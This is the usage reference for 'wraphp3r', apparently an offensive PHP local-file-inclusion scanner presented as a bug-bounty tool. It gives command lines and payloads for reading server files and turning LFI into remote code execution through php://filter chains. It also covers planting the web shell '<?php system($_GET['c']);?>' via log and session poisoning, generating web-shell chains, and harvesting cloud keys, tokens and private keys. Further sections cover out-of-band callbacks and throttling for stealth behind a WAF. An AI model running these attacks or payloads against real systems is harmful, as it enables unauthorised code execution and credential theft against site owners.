<h1>wraphp3r — Usage Reference</h1>

<p>Full flag reference and detailed explanations for every mode of <code>wraphp3r</code>. For a quick start, see <a href="README.md"><code>README.md</code></a>.</p>

<h2>Table of Contents</h2>

<ol>
  <li><a href="#1-positional-arguments">Positional arguments</a></li>
  <li><a href="#2-request-configuration">Request configuration</a></li>
  <li><a href="#3-authentication">Authentication</a></li>
  <li><a href="#4-payload-scope-and-intensity">Payload scope and intensity</a></li>
  <li><a href="#5-verification-and-output">Verification and output</a></li>
  <li><a href="#6-filter-chain-rce">Filter-chain RCE</a></li>
  <li><a href="#7-oob-confirmation">OOB confirmation</a></li>
  <li><a href="#8-session-and-log-poisoning">Session and log poisoning</a></li>
  <li><a href="#9-secret-extraction">Secret extraction</a></li>
  <li><a href="#10-crawling-and-waf">Crawling and WAF</a></li>
  <li><a href="#11-flag-cheat-sheet">Flag cheat sheet</a></li>
  <li><a href="#12-companion-generator">Companion generator</a></li>
  <li><a href="#13-output-format">Output format</a></li>
  <li><a href="#14-workflow-recommendations">Workflow recommendations</a></li>
</ol>

<hr>

<h2 id="1-positional-arguments">1. Positional arguments</h2>

<table>
  <thead>
    <tr>
      <th>Argument</th>
      <th>Required</th>
      <th>Description</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>url</code></td>
      <td>yes</td>
      <td>Target URL. May already contain other query parameters — the tested parameter is added or replaced.</td>
    </tr>
    <tr>
      <td><code>param</code></td>
      <td>conditional</td>
      <td>Name of the parameter to inject. Optional only if <code>--crawl</code> is used.</td>
    </tr>
  </tbody>
</table>

<pre><code class="language-bash">python3 wraphp3r.py "https://target.tld/page.php?lang=en" lang
</code></pre>

<p>The tool preserves other query parameters (<code>lang</code> is replaced, everything else is kept) and builds URLs by re-encoding the payload safely (<code>urllib.parse.quote(payload, safe='%')</code>).</p>

<hr>

<h2 id="2-request-configuration">2. Request configuration</h2>

<table>
  <thead>
    <tr>
      <th>Flag</th>
      <th>Default</th>
      <th>Description</th>
    </tr>
  </thead>
  <tbody>
    <tr><td><code>--method {GET,POST}</code></td><td><code>GET</code></td><td>HTTP method.</td></tr>
    <tr><td><code>--data "a=b&amp;c=d"</code></td><td>—</td><td>POST body fields. The tested parameter is injected into this body.</td></tr>
    <tr><td><code>--cookie "k=v; k2=v2"</code></td><td>—</td><td>Session cookies.</td></tr>
    <tr><td><code>--header "X: y"</code></td><td>—</td><td>Extra header (repeatable).</td></tr>
    <tr><td><code>--user-agent "..."</code></td><td><code>wraphper/2.0.</code></td><td>Custom User-Agent.</td></tr>
    <tr><td><code>--proxy "http://host:port"</code></td><td>—</td><td>HTTP/HTTPS proxy (Burp, mitmproxy, etc.).</td></tr>
    <tr><td><code>--timeout N</code></td><td><code>10</code></td><td>Per-request timeout in seconds.</td></tr>
    <tr><td><code>--follow-redirects</code></td><td>off</td><td>Follow 3xx redirects (useful for auth flows).</td></tr>
    <tr><td><code>--insecure</code></td><td>off</td><td>Disable SSL verification.</td></tr>
  </tbody>
</table>

<p><strong>POST example:</strong></p>

<pre><code class="language-bash">python3 wraphp3r.py "https://target.tld/api/render" template \
  --method POST --data "action=preview&amp;theme=default"
</code></pre>

<p>The body sent becomes <code>action=preview&amp;theme=default&amp;template=&lt;payload&gt;</code>.</p>

<p><strong>Proxy example (Burp):</strong></p>

<pre><code class="language-bash">python3 wraphp3r.py "https://target.tld/?page=x" page \
  --proxy "http://127.0.0.1:8080" --insecure
</code></pre>

<p>The client applies exponential backoff on <code>403</code>/<code>429</code> (up to <code>max_retries=2</code>), so rate-limited targets degrade gracefully instead of failing.</p>

<hr>

<h2 id="3-authentication">3. Authentication</h2>

<p>Two modes.</p>

<h3>3a. Cookie-based</h3>

<pre><code class="language-bash">python3 wraphp3r.py "https://target.tld/admin?page=x" page \
  --cookie "PHPSESSID=abc123; csrftoken=xyz"
</code></pre>

<h3>3b. Automated login</h3>

<table>
  <thead>
    <tr>
      <th>Flag</th>
      <th>Description</th>
    </tr>
  </thead>
  <tbody>
    <tr><td><code>--login-url URL</code></td><td>Login form URL.</td></tr>
    <tr><td><code>--login-user USER</code></td><td>Username value.</td></tr>
    <tr><td><code>--login-pass PASS</code></td><td>Password value.</td></tr>
    <tr><td><code>--login-user-field NAME</code></td><td>Form field name for username (default: <code>username</code>).</td></tr>
    <tr><td><code>--login-pass-field NAME</code></td><td>Form field name for password (default: <code>password</code>).</td></tr>
  </tbody>
</table>

<pre><code class="language-bash">python3 wraphp3r.py "https://target.tld/dashboard?view=profile" view \
  --login-url "https://target.tld/login" \
  --login-user "alice" \
  --login-pass "s3cret" \
  --login-user-field "email" \
  --login-pass-field "password"
</code></pre>

<p>How it works:</p>

<ol>
  <li><code>GET</code> the login page.</li>
  <li>Extract CSRF token — the tool looks for <code>name="csrf*" value="..."</code> patterns and injects the value into <code>csrf_token</code> and <code>csrfmiddlewaretoken</code> fields (covers Django, Laravel, most frameworks).</li>
  <li><code>POST</code> the credentials.</li>
  <li>Copy the resulting cookies into the scanner's session.</li>
</ol>

<p>Limitations: does not follow redirects on login by default (add <code>--follow-redirects</code>), does not handle JS-rendered logins (SAML, OAuth, React SPA). For those, use <code>--cookie</code> with a session captured via browser devtools.</p>

<hr>

<h2 id="4-payload-scope-and-intensity">4. Payload scope and intensity</h2>

<h3>4a. Intensity</h3>

<table>
  <thead>
    <tr>
      <th>Level</th>
      <th>Payload count (approx.)</th>
      <th>What it includes</th>
    </tr>
  </thead>
  <tbody>
    <tr><td><code>light</code></td><td>~500–1 500</td><td>Core traversals, <code>php://filter</code> base64 wrappers, <code>/etc/passwd</code>, common config files.</td></tr>
    <tr><td><code>normal</code> (default)</td><td>~3 000–8 000</td><td>Light + double-encoded traversals, null-byte bypasses, extension stripping, CVE payloads, filter chains.</td></tr>
    <tr><td><code>aggressive</code></td><td>~15 000–50 000</td><td>Normal + overlong UTF-8, deep traversal paths, exotic null-byte variants, per-extension fuzzing.</td></tr>
  </tbody>
</table>

<h3>4b. Custom targets</h3>

<table>
  <thead>
    <tr>
      <th>Flag</th>
      <th>Description</th>
    </tr>
  </thead>
  <tbody>
    <tr><td><code>--target-file PATH</code></td><td>Add a single file to test (repeatable).</td></tr>
    <tr><td><code>--target-dir PATH</code></td><td>Add a directory prefix.</td></tr>
    <tr><td><code>--target-list FILE</code></td><td>Load paths from a file, one per line.</td></tr>
  </tbody>
</table>

<pre><code class="language-bash">python3 wraphp3r.py "https://target.tld/?page=x" page \
  --target-file /var/www/html/config.php \
  --target-file /var/www/html/.env
</code></pre>

<p>When any custom target is set, the default <code>FILE_TARGETS</code> list is <strong>replaced</strong> (not extended). This is intentional — it keeps the scan focused on what you actually care about.</p>

<h3>4c. Smart mode</h3>

<p><code>--smart</code> analyzes PHP error messages in responses (<code>Warning: include(...)</code>, <code>failed to open stream</code>) to recover exposed paths and document roots, and adapts subsequent payloads. Useful when the target leaks absolute paths.</p>

<hr>

<h2 id="5-verification-and-output">5. Verification and output</h2>

<table>
  <thead>
    <tr>
      <th>Flag</th>
      <th>Description</th>
    </tr>
  </thead>
  <tbody>
    <tr><td><code>--no-validation</code></td><td>Skip the verification phase. Faster but produces false positives.</td></tr>
    <tr><td><code>--output FILE</code></td><td>Save results to a JSON file.</td></tr>
    <tr><td><code>--verbose</code>, <code>-v</code></td><td>Show each request's outcome.</td></tr>
  </tbody>
</table>

<h3>Verification phase (default, recommended)</h3>

<p>Every candidate with confidence &gt; 0.5 goes through independent verification:</p>

<ol>
  <li><strong>Echo detection</strong> — if the payload appears verbatim in the response, it's a reflection, not an include. Discarded.</li>
  <li><strong>File signature check</strong> — <code>/etc/passwd</code> must contain <code>root:x:0:0</code>; <code>.env</code> must contain <code>APP_KEY=</code> or similar. Generic "it looks like text" does not pass.</li>
  <li><strong>Independent variants</strong> — the same target is re-tested with different encodings (raw, URL-encoded, double-encoded) and null-byte suffixes. Success requires ≥2 independent hits.</li>
</ol>

<p>Findings that pass are marked <code>[VERIFIED]</code> in the summary and <code>verified: true</code> in JSON.</p>

<hr>

<h2 id="6-filter-chain-rce">6. Filter-chain RCE</h2>

<p>Turns LFI into arbitrary command execution via <code>php://filter</code> iconv chains. No upload, no writable file, no session needed.</p>

<table>
  <thead>
    <tr>
      <th>Flag</th>
      <th>Default</th>
      <th>Description</th>
    </tr>
  </thead>
  <tbody>
    <tr><td><code>--rce-command CMD</code></td><td><code>id</code></td><td>Command executed via <code>system()</code> inside the generated chain.</td></tr>
    <tr><td><code>--no-filter-chain</code></td><td>off</td><td>Disable filter-chain payloads entirely.</td></tr>
    <tr><td><code>--filter-chain-generator PATH</code></td><td>auto</td><td>Explicit path to <code>php_filter_chain_generator.py</code>.</td></tr>
  </tbody>
</table>

<pre><code class="language-bash">python3 wraphp3r.py "https://target.tld/?page=x" page --rce-command "id"
</code></pre>

<p>How confirmation works:</p>

<ul>
  <li>For <code>id</code>: requires regex <code>uid=\d+\([^)]+\)\s+gid=\d+\([^)]+\)</code>.</li>
  <li>For <code>whoami</code>: requires one of <code>root</code>, <code>www-data</code>, <code>apache</code>, <code>nginx</code>, <code>nobody</code> as a word.</li>
  <li>For <code>uname</code>: requires <code>Linux</code> + <code>x86_64</code>/<code>aarch64</code>.</li>
</ul>

<p>If matched, the finding is forced to <code>RCE</code> with confidence <code>0.99</code> and the summary prints <code>[+] RCE CONFIRMED ON TARGET</code>.</p>

<p><strong>Caveats:</strong></p>

<ul>
  <li>Requires glibc. musl (Alpine) targets will not produce a working chain.</li>
  <li>PHP 8.4+ may need an updated generator.</li>
  <li>The chain is long (~5–15 KB URL-encoded) and may be blocked by WAFs that cap URL length. If so, try the same payload via POST (<code>--method POST --data "page=x"</code>).</li>
</ul>

<h3>Where to get the generator</h3>

<p>The companion <code>php_filter_chain_generator.py</code> (shipped with <code>wraphp3r</code>) delegates to the Synacktiv implementation. It searches in this order:</p>

<ol>
  <li><code>$SYNACKTIV_GENERATOR</code> environment variable.</li>
  <li><code>~/.local/share/wraphp3r/php_filter_chain_generator.py</code> (cache).</li>
  <li><code>~/tools/php_filter_chain_generator.py</code>, <code>/opt/synacktiv/...</code>, system <code>PATH</code>.</li>
  <li>If none found, it auto-downloads from GitHub (4 URLs, validated content).</li>
</ol>

<pre><code class="language-bash">python3 php_filter_chain_generator.py --install
python3 php_filter_chain_generator.py --check
python3 php_filter_chain_generator.py --chain "&lt;?php system('id');?&gt;"
</code></pre>

<hr>

<h2 id="7-oob-confirmation">7. OOB confirmation</h2>

<p>For blind LFI — when the app includes the file but never returns its contents.</p>

<table>
  <thead>
    <tr>
      <th>Flag</th>
      <th>Default</th>
      <th>Description</th>
    </tr>
  </thead>
  <tbody>
    <tr><td><code>--oob-provider {interactsh,webhook}</code></td><td><code>interactsh</code></td><td>Backend to use.</td></tr>
    <tr><td><code>--interactsh-binary PATH</code></td><td><code>interactsh-client</code></td><td>Path to interactsh client.</td></tr>
    <tr><td><code>--webhook-token TOKEN</code></td><td>—</td><td>webhook.site token (for <code>webhook</code> provider).</td></tr>
  </tbody>
</table>

<h3>interactsh (preferred)</h3>

<pre><code class="language-bash">python3 wraphp3r.py "https://target.tld/?page=x" page \
  --oob-provider interactsh
</code></pre>

<p>Spawns <code>interactsh-client -json -v</code>, reads the assigned domain from its stdout, injects nonce-prefixed URLs into the payload set:</p>

<ul>
  <li><code>http://&lt;nonce&gt;.&lt;domain&gt;/</code></li>
  <li><code>https://&lt;nonce&gt;.&lt;domain&gt;/</code></li>
  <li><code>php://filter/convert.base64-encode/resource=http://&lt;nonce&gt;.&lt;domain&gt;/</code></li>
</ul>

<p>After the scan, polls for interactions for ~30s. Any hit is reported as <code>OOB_LFI</code> with confidence <code>0.99</code>.</p>

<h3>webhook.site (fallback)</h3>

<pre><code class="language-bash">python3 wraphp3r.py "https://target.tld/?page=x" page \
  --oob-provider webhook --webhook-token YOUR-TOKEN
</code></pre>

<p>Uses the public webhook.site API: <code>https://webhook.site/token/&lt;TOKEN&gt;/requests</code>. Simpler than interactsh (no binary), but the domain is public and may be blocked by egress filters.</p>

<hr>

<h2 id="8-session-and-log-poisoning">8. Session and log poisoning</h2>

<table>
  <thead>
    <tr>
      <th>Flag</th>
      <th>Description</th>
    </tr>
  </thead>
  <tbody>
    <tr><td><code>--session-id ID</code></td><td>Session ID for <code>sess_&lt;ID&gt;</code> file poisoning.</td></tr>
  </tbody>
</table>

<h3>Log poisoning</h3>

<p>Automatic when <code>--rce-command</code> is set. Before the scan, the tool sends a <code>GET</code> with:</p>

<pre><code>User-Agent: &lt;?php system($_GET['c']);?&gt;
</code></pre>

<p>Then includes common log paths (<code>/var/log/apache2/access.log</code>, <code>/var/log/nginx/access.log</code>, <code>C:/xampp/apache/logs/access.log</code>, etc.) which are part of the default target set.</p>

<h3>Session poisoning</h3>

<p>Requires <code>--session-id</code>, or picks up <code>PHPSESSID</code> from <code>--cookie</code> / the session jar:</p>

<pre><code class="language-bash">python3 wraphp3r.py "https://target.tld/?page=x" page \
  --cookie "PHPSESSID=abc123" \
  --session-id abc123
</code></pre>

<p>The tool sends a multipart POST with <code>PHP_SESSION_UPLOAD_PROGRESS</code> set and a file field whose name is a PHP payload, then includes <code>/tmp/sess_&lt;ID&gt;</code> (plus common session paths: <code>/var/lib/php/sessions/</code>, <code>/var/lib/php8/</code>, Windows temp).</p>

<hr>

<h2 id="9-secret-extraction">9. Secret extraction</h2>

<p>Runs automatically on every successful file read. Detectable secret types:</p>

<table>
  <thead>
    <tr>
      <th>Category</th>
      <th>Examples</th>
    </tr>
  </thead>
  <tbody>
    <tr><td>Cloud keys</td><td>AWS <code>AKIA...</code>, GCP <code>AIza...</code>, Azure connection strings</td></tr>
    <tr><td>Tokens</td><td>GitHub <code>ghp_...</code>, Slack <code>xox...</code>, Stripe <code>sk_live_...</code>, JWT</td></tr>
    <tr><td>Private keys</td><td><code>-----BEGIN RSA/EC/OPENSSH/PRIVATE KEY-----</code></td></tr>
    <tr><td>URLs</td><td><code>mysql://</code>, <code>postgres://</code>, <code>mongodb://</code>, <code>redis://</code></td></tr>
    <tr><td><code>.env</code></td><td>Any <code>KEY=value</code> line, plus common keys (<code>DB_PASSWORD</code>, <code>APP_KEY</code>, <code>JWT_SECRET</code>, <code>SECRET_KEY</code>, <code>AWS_ACCESS_KEY_ID</code>, ...)</td></tr>
    <tr><td>Passwords in code</td><td><code>password = "..."</code>, <code>apikey: "..."</code></td></tr>
    <tr><td>SSH</td><td><code>ssh-rsa AAAA...</code>, <code>ssh-ed25519 AAAA...</code></td></tr>
  </tbody>
</table>

<p>Disable with <code>--no-secrets</code>. Secret extraction is pure regex — no network. It runs on the normalized response body (after HTML-unescape and JSON pretty-print). If base64 content was detected and decoded, secrets are searched there too.</p>

<hr>

<h2 id="10-crawling-and-waf">10. Crawling and WAF</h2>

<h3><code>--crawl</code></h3>

<p>Crawls the target URL, extracts query-parameter names from HTML and internal links, then tests each. If nothing is found, falls back to a curated list of common LFI parameter names (<code>page</code>, <code>file</code>, <code>include</code>, <code>path</code>, <code>view</code>, <code>template</code>, <code>load</code>, <code>read</code>, <code>url</code>, <code>src</code>, <code>lang</code>, <code>content</code>, <code>layout</code>, <code>module</code>, <code>action</code>).</p>

<pre><code class="language-bash">python3 wraphp3r.py "https://target.tld/" --crawl
python3 wraphp3r.py "https://target.tld/" page --crawl
</code></pre>

<p>Multiplies request count by the number of discovered parameters. Prefer <code>--intensity light</code> and a healthy <code>--delay</code>.</p>

<h3>WAF detection</h3>

<p>Enabled by default. Before the scan, sends 3 canonical payloads and flags the run if ≥1/3 respond with <code>403</code>/<code>406</code>/<code>429</code>/<code>503</code>, or if the body mentions <code>cloudflare</code>, <code>incapsula</code>, or <code>akamai</code>. Warning is printed but the scan continues. Disable with <code>--no-waf-bypass</code>.</p>

<hr>

<h2 id="11-flag-cheat-sheet">11. Flag cheat sheet</h2>

<table>
  <thead>
    <tr>
      <th>Flag</th>
      <th>Default</th>
      <th>Description</th>
    </tr>
  </thead>
  <tbody>
    <tr><td><code>url</code> <code>param</code></td><td>—</td><td>Positional target and parameter.</td></tr>
    <tr><td><code>--method {GET,POST}</code></td><td>GET</td><td>HTTP method.</td></tr>
    <tr><td><code>--data "a=b"</code></td><td>—</td><td>POST body.</td></tr>
    <tr><td><code>--cookie "k=v"</code></td><td>—</td><td>Session cookies.</td></tr>
    <tr><td><code>--header "X: y"</code></td><td>—</td><td>Extra header (repeatable).</td></tr>
    <tr><td><code>--user-agent "..."</code></td><td><code>wraphper/2.0.</code></td><td>Custom UA.</td></tr>
    <tr><td><code>--proxy "http://..."</code></td><td>—</td><td>Proxy.</td></tr>
    <tr><td><code>--timeout N</code></td><td>10</td><td>Per-request timeout.</td></tr>
    <tr><td><code>--follow-redirects</code></td><td>off</td><td>Follow 3xx.</td></tr>
    <tr><td><code>--insecure</code></td><td>off</td><td>Skip SSL verification.</td></tr>
    <tr><td><code>--login-url URL</code></td><td>—</td><td>Automated login URL.</td></tr>
    <tr><td><code>--login-user USER</code></td><td>—</td><td>Username.</td></tr>
    <tr><td><code>--login-pass PASS</code></td><td>—</td><td>Password.</td></tr>
    <tr><td><code>--login-user-field NAME</code></td><td><code>username</code></td><td>Username form field.</td></tr>
    <tr><td><code>--login-pass-field NAME</code></td><td><code>password</code></td><td>Password form field.</td></tr>
    <tr><td><code>--intensity {light,normal,aggressive}</code></td><td>normal</td><td>Payload breadth.</td></tr>
    <tr><td><code>--target-file PATH</code></td><td>—</td><td>Custom target file (repeatable).</td></tr>
    <tr><td><code>--target-dir PATH</code></td><td>—</td><td>Custom directory.</td></tr>
    <tr><td><code>--target-list FILE</code></td><td>—</td><td>File with paths, one per line.</td></tr>
    <tr><td><code>--smart</code></td><td>off</td><td>Use path disclosures to refine payloads.</td></tr>
    <tr><td><code>--no-validation</code></td><td>off</td><td>Skip verification.</td></tr>
    <tr><td><code>--output FILE</code></td><td>—</td><td>Save JSON.</td></tr>
    <tr><td><code>--verbose</code>, <code>-v</code></td><td>off</td><td>Show every result.</td></tr>
    <tr><td><code>--oob-provider {interactsh,webhook}</code></td><td>interactsh</td><td>OOB backend.</td></tr>
    <tr><td><code>--interactsh-binary PATH</code></td><td><code>interactsh-client</code></td><td>interactsh client path.</td></tr>
    <tr><td><code>--webhook-token TOKEN</code></td><td>—</td><td>webhook.site token.</td></tr>
    <tr><td><code>--rce-command "cmd"</code></td><td><code>id</code></td><td>Filter-chain command.</td></tr>
    <tr><td><code>--no-filter-chain</code></td><td>off</td><td>Disable filter chains.</td></tr>
    <tr><td><code>--filter-chain-generator PATH</code></td><td>auto</td><td>Explicit generator path.</td></tr>
    <tr><td><code>--session-id ID</code></td><td>—</td><td>Session ID for poisoning.</td></tr>
    <tr><td><code>--no-secrets</code></td><td>off</td><td>Disable secret extraction.</td></tr>
    <tr><td><code>--crawl</code></td><td>off</td><td>Crawl for parameters.</td></tr>
    <tr><td><code>--no-waf-bypass</code></td><td>off</td><td>Disable WAF probe.</td></tr>
  </tbody>
</table>

<hr>

<h2 id="12-companion-generator">12. Companion generator</h2>

<p><code>php_filter_chain_generator.py</code> is a small wrapper that locates (or downloads) the <strong>Synacktiv</strong> implementation and calls it. It does <strong>not</strong> re-implement the iconv tables — those are empirically derived and must come from the upstream project.</p>

<table>
  <thead>
    <tr>
      <th>Command</th>
      <th>Purpose</th>
    </tr>
  </thead>
  <tbody>
    <tr><td><code>--install</code></td><td>Download and cache the Synacktiv generator.</td></tr>
    <tr><td><code>--check</code></td><td>Validate environment (PHP, iconv, generator, generation).</td></tr>
    <tr><td><code>--chain "&lt;code&gt;"</code></td><td>Generate a chain for arbitrary PHP code.</td></tr>
    <tr><td><code>--webshell PARAM</code></td><td>Generate a chain with <code>system($_GET[PARAM])</code>.</td></tr>
    <tr><td><code>--generator PATH</code></td><td>Override the generator path for one call.</td></tr>
    <tr><td><code>--no-auto-install</code></td><td>Do not auto-download on <code>--chain</code>.</td></tr>
  </tbody>
</table>

<p>Cache location: <code>~/.local/share/wraphp3r/php_filter_chain_generator.py</code>. Environment override: <code>export SYNACKTIV_GENERATOR=/path/to/php_filter_chain_generator.py</code>.</p>

<p>The main tool invokes the companion as <code>subprocess.run([sys.executable, "php_filter_chain_generator.py", "--chain", code])</code> and reads the chain from stdout. If the companion fails or is unavailable, filter-chain payloads are silently omitted — the scan still runs as pure LFI.</p>

<hr>

<h2 id="13-output-format">13. Output format</h2>

<h3>Console</h3>

<p>Progress spinner during scanning (suppressed if stderr is not a TTY):</p>

<pre><code>[|] Tested: 1240 | Findings: 0 | Active Workers: 20
</code></pre>

<p>Verbose per-request line:</p>

<pre><code>[*] php://filter/convert.base64-encode/resource=/etc/passwd | 200 | LFI | 0.95 | Content: root:x:0:0 | 42 passwd entries
</code></pre>

<p>Final summary:</p>

<pre><code>=== SUMMARY ===
Total tested: 8421
Findings: 2
Detected PHP: 8.2.15
Detected glibc: 2.35
CVE payloads used: 4
[+] RCE CONFIRMED ON TARGET
LFI (conf=0.98) [VERIFIED]: php://filter/convert.base64-encode/resource=/etc/passwd
  Entries extracted: 42
  Content: root:x:0:0 | daemon:x:1:1 | ...
</code></pre>

<h3>JSON</h3>

<pre><code class="language-json">{
  "scan_info": {
    "total_tested": 8421,
    "duration": 184.3,
    "findings_count": 2,
    "detected_php_version": "8.2.15",
    "detected_glibc_version": "2.35",
    "cve_payloads_used": 4,
    "rce_confirmed": true,
    "waf_detected": false
  },
  "findings": [
    {
      "type": "LFI",
      "confidence": 0.98,
      "payload": "php://filter/convert.base64-encode/resource=/etc/passwd",
      "url": "https://target.tld/?page=...",
      "details": {
        "passwd_count": 42,
        "passwd_lines": ["root:x:0:0:...", "..."],
        "secrets": { "aws_access_key": ["AKIA..."] }
      },
      "content_snippet": "root:x:0:0 | daemon:x:1:1 | ...",
      "verified": true
    }
  ]
}
</code></pre>

<hr>

<h2 id="14-workflow-recommendations">14. Workflow recommendations</h2>

<h3>Recommended sequence in bug bounty</h3>

<ol>
  <li><strong>Recon</strong> — <code>--crawl --intensity light --output recon.json</code>.</li>
  <li><strong>Focused scan</strong> — known parameter, <code>--target-file</code> for app-specific configs, <code>--rce-command "id"</code>.</li>
  <li><strong>Escalation</strong> — if LFI confirmed but RCE failed, <code>--target-list secrets.txt</code> for <code>.env</code>, <code>.git/config</code>, keys.</li>
  <li><strong>Stealth retry</strong> — if WAF detected, drop to <code>--threads 2 --delay 2 --intensity light</code>.</li>
</ol>

<h3>Default settings that matter</h3>

<ul>
  <li><code>--threads 20</code> is fine for staging, too high for production. Drop to <code>2–5</code> behind a WAF.</li>
  <li><code>--delay 0.05</code> is fine for local, too aggressive for real targets. Use <code>1.0–2.0</code> for stealth.</li>
  <li>Verification (default) adds ~10 requests per candidate. Worth it — the alternative is false positives in your report.</li>
</ul>

<h3>False-positive triage</h3>

<ol>
  <li>Re-run with <code>-v</code> and note the exact payload.</li>
  <li>Send that payload manually (<code>curl</code>, Burp Repeater).</li>
  <li>Check if the response is a reflection (<code>is_echo</code>), an error page, or an actual file.</li>
  <li>If it's a reflection that slipped through: report the payload as a bug in <code>wraphp3r</code> issues, not to the target's bug bounty.</li>
</ol>
